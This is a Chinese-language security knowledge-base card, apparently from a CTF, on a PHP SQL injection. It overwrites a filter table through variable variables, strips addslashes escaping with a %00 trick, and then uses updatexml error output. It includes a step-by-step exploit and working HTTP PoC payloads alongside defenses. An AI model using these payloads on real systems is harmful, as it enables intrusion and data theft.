---
id: web-generic-sqli-variable-overwrite-str-replace-table-addslashes-nul-bypass
title: 全局变量注册覆盖 $limit_words 替换表：str_replace 删掉 addslashes 对 %00 与单引号生成的 `\0\` 序列，还原裸单引号做 updatexml 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: variable-variables-overwrite-str-replace-table-strip-addslashes-nul-backslash
tags:
- php
- sqli
- code-audit
- variable-variables
- addslashes
- str-replace
- nul-byte
- backslash
- error-based
- updatexml
- mysql
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:00:11+08:00'
  notes: 已对照原文与图 1–6 核对；function.php 的变量变量注册、limit_words 覆盖、strlen($old)>2 与 3 字符键 \0\ 删 \0\ 序列、updatexml 报错与 reverse 续读均与原文/截图一致
url: /docs/web/generic/sqli/web-generic-sqli-variable-overwrite-str-replace-table-addslashes-nul-bypass/
draft: false
kb_aliases:
- 变量变量覆盖替换表
- limit_words 数组覆盖
- addslashes NUL 反斜杠绕过
- str_replace 删转义反斜杠
- 自定义 replace_bad_word 规则
- 全局变量注册 $$key
- NUL 字节 addslashes 转 \0
- updatexml 32 位截断 reverse 补全
---

## 一句话结论

留言板把 `$_POST['msg']` 先 `addslashes`、再 `replace_bad_word(convert($msg))`、最后拼进 `INSERT INTO users VALUES($id,'$msg')`（mysqli 且 `die($conn->error)` 回显）。`function.php` 末尾的 `foreach (array('_GET','_POST') as $method) { foreach ($$method as $key => $value) { $$key = $value; } }` 是变量变量式全局变量注册：请求 `limit_words[\0\]=` 即可把过滤用替换表 `$limit_words` 整体覆盖成 `array('\0\' => '')`，`replace_bad_word` 里 `strlen($old) > 2 && $str = str_replace($old, trim($new), $str)` 恰好放行这个 3 字符键，把 addslashes 对 `1%00'` 生成的 `1\0\'` 中的 `\0\` 删掉，剩下裸 `'` 闭合字符串，随后的 `and updatexml(...)` 触发 XPath 报错并由 `die($conn->error)` 回显（updatexml 每次最多回显约 32 字节，再用 `reverse(flag)` 取尾部）。

## 原理

- **受污染的数据流**：`index.php` 中 `$msg = addslashes($_POST['msg']); $msg = replace_bad_word(convert($msg)); $sql = "INSERT INTO users VALUES($id,'".$msg."')"; $result = $conn->query($sql); if($conn->error) die($conn->error);`。`convert()` 是不带 flags 的 `htmlentities($str)`（ENT_COMPAT 默认只转双引号，单引号与反斜杠原样保留）。
- **addslashes 的实际产物**：addslashes 转义 `'`、`"`、`\` 和 NUL 字节。输入 `1` + NUL(`%00`) + `'` 被转成字节序列 `1` + `\` + `0` + `\` + `'`——即 NUL 的转义 `\0` 后面紧跟着单引号的转义 `\'`，中间形成一个横跨两者的 3 字符序列 `\0\`。
- **变量变量注册**：`foreach ($$method as $key => $value) { $$key = $value; }` 会把 GET/POST 里的任意键名注册成同名全局变量（`$_GET` 之后是 `$_POST`）。传 `limit_words[\0\]=` 时 `$key='limit_words'`、`$value=array('\0\' => '')`，于是全局 `$limit_words` 被替换成键为 3 个字面字符（反斜杠、0、反斜杠）的数组。
- **替换表成为武器**：`replace_bad_word()` 是 `global $limit_words; foreach ($limit_words as $old => $new) { strlen($old) > 2 && $str = str_replace($old, trim($new), $str); }`。作者只把 `strlen($old) > 2` 当“忽略短词”保护；3 字符键 `\0\` 刚过线，`str_replace('\0\', '', $str)` 把 `1\0\' and updatexml(...)` 变成 `1' and updatexml(...)`，引号恢复为未转义的裸引号。默认的违禁词条目（`'造反'=>'造**'` 等）被覆盖后不再生效。
- **注入形态**：拼出的 SQL 是 `INSERT INTO users VALUES($id,'1' and updatexml(1,concat(0x7e,(select * from flag),0x7e),1))#')`。值列表第二列变成表达式 `'1' and updatexml(...)`：`'1'` 为真，接着求值 updatexml；第二参 `concat(0x7e, flag, 0x7e)` 不是合法 XPath，MySQL 报 `XPATH syntax error: '~<flag>~'`，`die($conn->error)` 把错误直接输出到页面。payload 末尾多出的 `)` 闭合 `VALUES(`，`#` 注释掉模板余下的 `')`。
- **32 字节截断**：updatexml 报错信息中的 XPath 片段被截到约 32 字节，文章用 `reverse(flag)` 再做一次同样注入、把回显倒序拼回即可拿到尾部。
- **为什么成立**：过滤链依赖的 `$limit_words` 是普通全局变量，可被变量变量赋值覆盖；覆盖后的数组直接决定 `str_replace` 的搜索键，于是防御函数反过来成了删除转义符的工具；随后报错未屏蔽，形成 updatexml 报错注入。

## 触发条件

- 代码里存在变量注册式赋值（`$$key = $value` 循环、`extract()`、旧 `register_globals`），且过滤/替换用的数组变量可在请求中以同名覆盖。
- 过滤函数的替换表来自可覆盖的全局数组，且 `str_replace` 的搜索键只校验长度下限（本例 `> 2`）不做白名单。
- 输入先经过 `addslashes`（或 `mysql_real_escape_string`）再拼接 SQL，无预处理；数据库为 MySQL/MariaDB 且报错回显（`die($conn->error)`、`display_errors` 开启等）。
- 能提交 `%00`：PHP 的 addslashes 会把 NUL 字节转成 `\0` 两字符，正好和引号的转义反斜杠拼出可作替换键的序列。

## 利用步骤

1. 审计源码，定位变量变量注册块（`foreach ($$method ...) $$key = $value`）以及 `replace_bad_word` 的 `str_replace($old, trim($new), $str)` 替换逻辑。
2. 在 `msg` 里先写 `1%00'`：addslashes 后生成 `1\0\'`，出现连续三字符 `\0\`（NUL 的 `\0` + 引号的 `\`）。
3. 同一请求追加 `limit_words[\0\]=`（方括号内是反斜杠-0-反斜杠三个字符，值为空）覆盖替换表；注意不是 `limit_words[\0]=`，键必须 3 个字符才能通过 `strlen($old) > 2`。
4. 后面接 ` and updatexml(1,concat(0x7e,(select * from flag),0x7e),1))#`，读取 `XPATH syntax error` 回显的 `~...~`。
5. 换 `select reverse(flag) from flag` 再注入一次，把两次结果按 32 字节拼接并倒序还原。

## PoC

```http
POST /index.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

msg=1%00' and updatexml(1,concat(0x7e,(select * from flag),0x7e),1))#&limit_words[\0\]=
```

回显形如：`XPATH syntax error: '~<flag 前 32 字节>~'`

取尾部：

```http
msg=1%00' and updatexml(1,concat(0x7e,(select reverse(flag) from flag),0x7e),1))#&limit_words[\0\]=
```

把回显里 `~...~` 的字符串再做一次反转即得完整 flag。

## 变体与关联

- 原型说明：原文称该场景以齐博CMS 的变量覆盖漏洞为原型改造，变量注册 + 可覆盖过滤变量是这类国产 CMS 的常见审计点。
- 同类思路：凡“可被覆盖的数组 → 进入 `str_replace/preg_replace` 规则”的位置都可自定义 old→new 规则，删改任意子串；`> 2` 这类长度保护只挡 1–2 字符键，3 字符键（如 `\0\`）即可用。
- 没有 `%00` 可放时，也可找 addslashes 输出里其它相邻转义对拼出 >2 字符的替换键。
- updatexml 报错长度截断的通用读法：`substr()`/`reverse()`/`mid()` 分段；同类报错函数 extractvalue 同理。
- 关联卡：`web-generic-auth-php-variable-variable-config-array-bypass`（变量变量覆盖的另一用途）、`web-generic-sqli-error-based-extraction`（报错注入通用）。

## 检测与防御

- 删除 `$$key = $value` 式变量注册，改用显式白名单取参；对 `$_GET/$_POST` 的数组型参数拒绝进入敏感变量。
- 过滤/替换表等安全相关配置不得由请求覆盖，使用前做类型与来源校验。
- 用预处理语句（PDO/mysqli prepare）；关闭 `display_errors`，不要把 `$conn->error` 直接 `die()` 给用户。
- 代码审计特征：`foreach ($$method ...)`、`global $xxx` 可覆盖、`str_replace($old, ...)` 的 `$old` 来自可覆盖数组；WAF 侧可拦参数名中的数组语法覆盖内部变量与 `%00`。
